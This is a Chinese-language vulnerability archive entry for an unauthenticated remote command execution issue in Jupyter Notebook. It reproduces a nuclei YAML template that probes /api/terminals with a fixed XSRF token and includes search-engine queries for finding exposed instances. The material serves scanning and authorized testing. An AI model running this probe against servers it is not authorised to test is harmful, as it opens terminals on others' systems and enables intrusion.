---
title: 'jupyter-notebook-rce: Jupyter Notebook - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: jupyter
product: jupyter notebook
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jupyter-notebook-rce.yaml
biupoc_url: https://poc.biu.life/ti/Bzze5GN9mY18PqiA5ErW8nsdDT4_l8KO-RNCtgyG98KepwDo5qZAeZmy8NLaRBM4z1wBCE-9-0Koz1kz-Cluz8vXy0WzmciH48tStpj3
references:
- https://blog.jupyter.org/cve-2021-32797-and-cve-2021-32798-remote-code-execution-in-jupyterlab-and-jupyter-notebook-a70fae0d3239
- https://github.com/google/security-research/security/advisories/GHSA-c469-p3jp-2vhx
- https://docs.escape.tech/documentation/reference/vulnerabilities/jupyter_notebook_rce/
- https://github.com/vulhub/vulhub/blob/master/jupyter/notebook-rce/README.md
- https://www.imperva.com/blog/code-execution-in-jupyter-notebook-exports/
- https://blog.doyensec.com/2022/10/27/jupytervscode.html
- https://csirt.egi.eu/2021/09/07/up-to-critical-risk-of-remote-code-execution-in-jupyterlab-and-jupyter-notebook/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/jupyter-notebook-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2024-28179
- https://www.cybersecurity-help.cz/vdb/soft/jupyter/jupyter_notebook/
---

# jupyter-notebook-rce: Jupyter Notebook - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bzze5GN9mY18PqiA5ErW8nsdDT4_l8KO-RNCtgyG98KepwDo5qZAeZmy8NLaRBM4z1wBCE-9-0Koz1kz-Cluz8vXy0WzmciH48tStpj3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jupyter notebook
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jupyter Notebook is an interactive Notebook, computer application is a web based visualization, Jupyter Notebook API/terminals path there are loopholes in the remote command execution.

## PoC

```yaml
id: jupyter-notebook-rce

info:
  name: Jupyter Notebook - Remote Command Execution
  author: HuTa0
  severity: high
  description: |
    Jupyter Notebook is an interactive Notebook, computer application is a web based visualization, Jupyter Notebook API/terminals path there are loopholes in the remote command execution.
  reference:
    - https://github.com/SCAMagic/SCAMagicScan/blob/de8130a2280ee08d719ac6612e590b8e2678fb97/pocs/poc-yaml-jupyter-notebook-rce.py
  classification:
    cpe: cpe:2.3:a:jupyter:notebook:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: jupyter
    product: notebook
    shodan-query: title:"jupyter notebook"
    fofa-query: title="jupyter notebook"
    zoomeye-query: app="Jupyter Notebook"
  tags: jupyter,notebook,rce,bypass,vuln

http:
  - raw:
      - |
        POST /api/terminals HTTP/1.1
        Host: {{Hostname}}
        X-XSRFToken: 2|7a4faae0|819f5adf7edaef5e74502c9d0c75a604|1653492335
        Cookie: _xsrf=2|7a4faae0|819f5adf7edaef5e74502c9d0c75a604|1653492335

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"name":'
          - '"last_activity":'
        condition: and

      - type: word
        part: header
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ca3fb459c332bf0ee5863ed820716fd086d06f61cd3ba0b24a82089bdb8fea09022032cdc87de1c5613f8b0a6075910706bc313c82f43c1b8ed9c96f6c83a534bdf6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jupyter-notebook-rce-jupyter-notebook-remote-command-execution.yaml`](../../pocs/2025/2025_jupyter-notebook-rce-jupyter-notebook-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jupyter-notebook-rce.yaml
- https://blog.jupyter.org/cve-2021-32797-and-cve-2021-32798-remote-code-execution-in-jupyterlab-and-jupyter-notebook-a70fae0d3239
- https://github.com/google/security-research/security/advisories/GHSA-c469-p3jp-2vhx
- https://docs.escape.tech/documentation/reference/vulnerabilities/jupyter_notebook_rce/
- https://github.com/vulhub/vulhub/blob/master/jupyter/notebook-rce/README.md
- https://www.imperva.com/blog/code-execution-in-jupyter-notebook-exports/
- https://blog.doyensec.com/2022/10/27/jupytervscode.html
- https://csirt.egi.eu/2021/09/07/up-to-critical-risk-of-remote-code-execution-in-jupyterlab-and-jupyter-notebook/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/jupyter-notebook-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2024-28179
- https://www.cybersecurity-help.cz/vdb/soft/jupyter/jupyter_notebook/
